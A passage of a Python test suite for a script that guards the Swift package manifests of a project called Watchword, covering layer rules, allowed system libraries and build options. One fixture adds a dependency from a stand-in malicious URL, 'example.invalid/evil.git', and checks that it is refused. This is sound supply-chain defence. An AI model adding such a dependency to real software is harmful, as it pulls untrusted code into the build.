                           ("publicHeadersPath", "include"), ("pkgConfig", "sqlite3"), ("providers", [{"apt": [["x"]]}]),
                           ("aLaterSwiftPMs", True)):
            with self.subTest(key=key):
                target = {"name": "WatchwordKit", "type": "regular", "dependencies": [], "settings": [], key: value}
                self.dump(manifest(targets=[target]))
                self.assert_refused(f"WatchwordKit: {key} is not permitted")
        for key, value in (("pkgConfig", "sqlite3"), ("providers", [{"apt": [["x"]]}]), ("cLanguageStandard", "c11"),
                           ("traits", [{"name": "default"}])):
            with self.subTest(package_key=key):
                self.dump(manifest(**{key: value}))
                self.assert_refused(f"the package: {key} is not permitted")
        self.dump(manifest(pkgConfig=None, providers=None, traits=[], name="Watchword", platforms=[{"platformName": "ios"}]))
        self.assert_passes()

    def test_the_checks_that_were_there_still_hold(self):
        other = json.loads(json.dumps(CRYPTO))
        other["sourceControl"][0]["location"]["remote"][0]["urlString"] = "https://example.invalid/evil.git"
        self.dump(manifest(dependencies=[CRYPTO, other]))
        self.assert_refused("only one package dependency is allowed")
        target = {"name": "Native", "type": "binary", "dependencies": [], "settings": []}
        self.dump(manifest(targets=[target]))
        self.assert_refused("Native: target type binary is not permitted")


class FuzzManifestTests(TripwireTestCase):
    """Fuzz/, the harness's package, held to the same list of what a target may hold."""

    def setUp(self):
        super().setUp()
        os.makedirs(self.path("Fuzz"))
        for name in ("Package.swift", "Package.resolved"):
            shutil.copy(os.path.join(support.ROOT, "Fuzz", name), self.path("Fuzz", name))
        self.fuzz()

    def fuzz(self, target=None, **changes):
        harness = {"name": "WatchwordFuzz", "type": "executable", "dependencies": [], "settings": [], **(target or {})}
        document = {"dependencies": [{"fileSystem": [{"identity": "watchword", "path": self.scratch}]}],
                    "products": [{"name": "WatchwordFuzz", "targets": ["WatchwordFuzz"], "type": {"executable": None}}],
                    "swiftLanguageVersions": ["6"], "targets": [harness], **changes}
        self.write("fuzz.json", json.dumps(document))

    def run_script(self, *arguments):
        return self.run_process(["bash", SCRIPT, *arguments], STUB_MANIFEST=self.path("manifest.json"),
                                STUB_FUZZ_MANIFEST=self.path("fuzz.json"))

    def test_the_harness_as_the_repository_has_it_passes(self):
        self.assert_passes()

    def test_its_target_holds_no_setting_and_nothing_unknown(self):
        for setting in ManifestTests.SETTINGS[:3]:
            with self.subTest(setting=setting):
                self.fuzz({"settings": [setting]})
                self.assert_refused("WatchwordFuzz: setting " + next(iter(setting["kind"])))
        self.fuzz({"resources": [{"path": "x"}]})
        self.assert_refused("WatchwordFuzz: resources is not permitted")
        self.fuzz(pkgConfig="sqlite3")
        self.assert_refused("the package: pkgConfig is not permitted")
        self.fuzz({"type": "system"})
        self.assert_refused("WatchwordFuzz: target type system is not permitted")


class SystemLibraryTests(TripwireTestCase):
    """One system library, `CSQLite`, for SecureMemory on Linux (ADR 0012, D3): any widening of that is refused."""

    LINUX = {"platformNames": ["linux"]}

    def package(self, library=None, dependency=None, others=(), **changes):
        """The manifest with CSQLite as Package.swift has it, `library` laid over it, `dependency` in place of
        SecureMemory's on it, and other targets beside them."""
        sqlite = {"name": "CSQLite", "type": "system", "pkgConfig": "sqlite3", "dependencies": [], "settings": [],
                  **(library or {})}
        used = dependency or {"target": ["CSQLite", self.LINUX]}
        memory = {"name": "SecureMemory", "type": "regular", "dependencies": [used], "settings": []}
        products = [{"name": "SecureMemory", "targets": ["SecureMemory"], "type": {"library": ["automatic"]}}]
        self.dump(manifest(targets=[sqlite, memory, *others], **{"products": products, **changes}))

    def test_the_one_allowed_passes(self):
        self.package()
        self.assert_passes()
        self.package(dependency={"byName": ["CSQLite", self.LINUX]})
        self.assert_passes()

    def test_another_system_library_or_another_kind_of_csqlite_is_refused(self):
        other = {"name": "CZlib", "type": "system", "pkgConfig": "sqlite3", "dependencies": [], "settings": []}
        self.package(others=[other])
        self.assert_refused("CZlib: target type system is not permitted")
        for kind in ("regular", "binary", "test", "macro"):
            with self.subTest(kind=kind):
                self.package(library={"type": kind})
                self.assert_refused(f"CSQLite: target type {kind} is not permitted")

    def test_what_it_names_is_fixed(self):
        for change, expected in (
            ({"pkgConfig": "sqlcipher"}, "a system library takes pkgConfig sqlite3 and no providers"),
            ({"pkgConfig": None}, "a system library takes pkgConfig sqlite3 and no providers"),
            ({"providers": [{"apt": [["libsqlite3-dev"]]}]}, "a system library takes pkgConfig sqlite3 and no providers"),
            ({"path": "Elsewhere"}, "custom path/sources are not permitted"),
            ({"dependencies": [{"byName": ["WatchwordModel", None]}]}, "a system library depends on nothing"),
        ):
            with self.subTest(change=change):
                self.package(library=change)
                self.assert_refused("CSQLite: " + expected)

    def test_only_secure_memory_on_linux_may_use_it(self):
        expected = "only SecureMemory may depend on CSQLite, and on Linux only"
        for form in ("target", "byName"):
            for condition in (None, {"platformNames": ["macos"]}, {"platformNames": ["linux", "macos"]},
                              {"platformNames": ["linux"], "config": "debug"}, {"platformNames": []}):
                with self.subTest(form=form, condition=condition):
                    self.package(dependency={form: ["CSQLite", condition]})
                    self.assert_refused("SecureMemory: " + expected)
            for kind in ("regular", "test"):
                with self.subTest(form=form, kind=kind):
                    user = {"name": "Other", "type": kind, "dependencies": [{form: ["CSQLite", self.LINUX]}], "settings": []}
                    self.package(others=[user])
                    self.assert_refused("Other: " + expected)

    def test_no_product_offers_it(self):
        products = [{"name": "Database", "targets": ["SecureMemory", "CSQLite"], "type": {"library": ["automatic"]}}]
        self.package(products=products)
        self.assert_refused("product Database offers CSQLite")


class LayerTests(TripwireTestCase):
    """The layers of ADR 0012 (D1), held in the manifest: which target may depend on which, and that what is for tests
    alone reaches no product. That the lists name every target the package has is `mise run audit:dependencies`, on the
    manifest itself."""

    CORE = ("WatchwordModel", "WatchwordMatching", "WatchwordGenerator", "WatchwordEnvelope", "WatchwordCrypto",
            "WatchwordStore", "WatchwordSync", "WatchwordSharing", "WatchwordHygiene", "WatchwordInterchange",
            "WatchwordAutoFill", "WatchwordKit", "WatchwordPresentation")
    COMMON, APPLE, LINUX = "WatchwordCommonServices", "WatchwordAppleServices", "WatchwordLinuxServices"
    SUPPORT, COMMON_SUPPORT, APPLE_SUPPORT = (
        "WatchwordTestSupport", "WatchwordCommonServicesTestSupport", "WatchwordAppleServicesTestSupport")
    TEST_ONLY = (SUPPORT, LINUX, COMMON_SUPPORT, APPLE_SUPPORT)
    # Beside the core and SecureMemory, which each of these may use.
    SERVICE_EDGES = {
        (APPLE, COMMON), (LINUX, COMMON), (SUPPORT, LINUX), (COMMON_SUPPORT, SUPPORT), (COMMON_SUPPORT, COMMON),
        (APPLE_SUPPORT, COMMON_SUPPORT), (APPLE_SUPPORT, SUPPORT), (APPLE_SUPPORT, APPLE),
    }
    CRYPTO = {"product": ["Crypto", "swift-crypto", None, None]}

    def package(self, name, *dependencies, kind="regular", **changes):
        target = {"name": name, "type": kind, "dependencies": list(dependencies), "settings": []}
        self.dump(manifest(targets=[target], **changes))

    def test_every_edge_between_the_modules_is_allowed_or_refused_as_the_layers_say(self):
        services = (self.COMMON, self.APPLE, *self.TEST_ONLY)
        regular = (*self.CORE, "SecureMemory", *services)
        for name in regular:
            allowed, refused = [], []
            for other in regular:
                if name == other:
                    continue
                to_base = other in self.CORE or other == "SecureMemory"
                fine = to_base and name != "SecureMemory" or (name, other) in self.SERVICE_EDGES
                (allowed if fine else refused).append(other)
            with self.subTest(target=name):
                self.package(name, *({"byName": [other, None]} for other in allowed))
                self.assert_passes()
                self.package(name, *({"byName": [other, None]} for other in refused))
                result = self.run_script()
                self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
                for other in refused:
                    message = (f"{name}: production target depends on {other}, which is for test targets only"
                               if other in self.TEST_ONLY and name not in self.TEST_ONLY
                               else f"{name}: may not depend on {other} (the layers")
                    self.assertIn(message, result.stdout)

    def test_an_edge_is_read_in_every_form(self):
        for dependency in ({"byName": [self.APPLE, None]}, {"target": [self.APPLE, None]},
                           {"target": [self.APPLE, {"platformNames": ["macos"]}]},
                           {"product": [self.APPLE, None, None, None]}):
            with self.subTest(dependency=dependency):
                self.package("WatchwordKit", dependency)
                self.assert_refused(f"WatchwordKit: may not depend on {self.APPLE}")
        self.package("WatchwordKit", {"aLaterSwiftPMs": {}})
        self.assert_refused("WatchwordKit: may not depend on something this cannot name")

    def test_a_regular_target_in_no_list_is_refused_until_it_is_put_in_one(self):
        self.package("WatchwordDatabase", {"byName": ["SecureMemory", None]})
        self.assert_refused("WatchwordDatabase: no layer of ADR 0012 (D1) names it",
                            "WatchwordDatabase: may not depend on SecureMemory")
        self.package("WatchwordDatabase")
        self.assert_refused("WatchwordDatabase: no layer of ADR 0012 (D1) names it")

    def test_a_test_target_may_depend_on_any_of_them(self):
        self.package("WatchwordAnythingTests", self.CRYPTO,
                     *({"byName": [name, None]} for name in (*self.CORE, self.COMMON, self.APPLE, *self.TEST_ONLY)),
                     kind="test")
        self.assert_passes()

    def test_swift_crypto_is_the_core_s(self):
        for name in (*self.CORE, "SecureMemory", self.SUPPORT):
            with self.subTest(target=name):
                self.package(name, self.CRYPTO)
                self.assert_passes()
        for name in (self.COMMON, self.APPLE, self.LINUX, self.COMMON_SUPPORT, self.APPLE_SUPPORT):
            with self.subTest(target=name):
                self.package(name, self.CRYPTO)
                self.assert_refused(f"{name}: only the core, SecureMemory and WatchwordTestSupport may use Crypto")

    def test_no_product_offers_what_is_for_tests_alone(self):
        for name in self.TEST_ONLY:
            with self.subTest(target=name):
                self.package(name, products=[
                    {"name": "WatchwordKit", "targets": ["WatchwordKit", name], "type": {"library": ["automatic"]}}])
                self.assert_refused(f"product WatchwordKit offers {name}, which is for test targets only")

    def test_no_product_offers_a_test_target(self):
        self.package("WatchwordKitTests", kind="test", products=[
            {"name": "Tests", "targets": ["WatchwordKitTests"], "type": {"library": ["automatic"]}}])
        self.assert_refused("product Tests offers WatchwordKitTests, which is for test targets only")


class CheckoutsOptionTests(TripwireTestCase):
    """`--checkouts <directory>`: the sources an Xcode build compiles, against the allowed commits. What it accepts
    and refuses is tested through the app tasks that call it, with real git checkouts (test_app_tasks.py); here, that
    it is the script's one option and that the option it replaced is gone."""

    def test_a_directory_with_no_checkouts_fails_and_says_what_is_there(self):
        os.makedirs(self.path("packages"))
        result = self.run_script("--checkouts", self.path("packages"))
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("checkouts is not a directory", result.stdout)
        self.assertIn("::group::What xcodebuild left in the source packages directory", result.stdout)
        self.assertIn("workspace-state.json does not exist", result.stdout)
        result = self.run_script("--checkouts", self.path("nowhere"))
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("nowhere does not exist", result.stdout)

    def test_a_workspace_state_that_cannot_be_read_does_not_stop_the_report(self):
        self.write(os.path.join("packages", "workspace-state.json"), "{ not json")
        result = self.run_script("--checkouts", self.path("packages"))
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("workspace-state.json could not be read", result.stdout)
        self.assertIn("::endgroup::", result.stdout)

    def test_the_option_needs_its_directory_and_is_the_only_one(self):
        self.assertEqual(self.run_script("--checkouts").returncode, 2)
        self.assertEqual(self.run_script("--checkouts", "").returncode, 2)
        self.assertEqual(self.run_script("--something-else").returncode, 2)
        # Xcode writes no Package.resolved for this project, so reading one was never evidence.
        self.assertEqual(self.run_script("--resolved-file", self.path("Package.resolved")).returncode, 2)


if __name__ == "__main__":
    unittest.main()
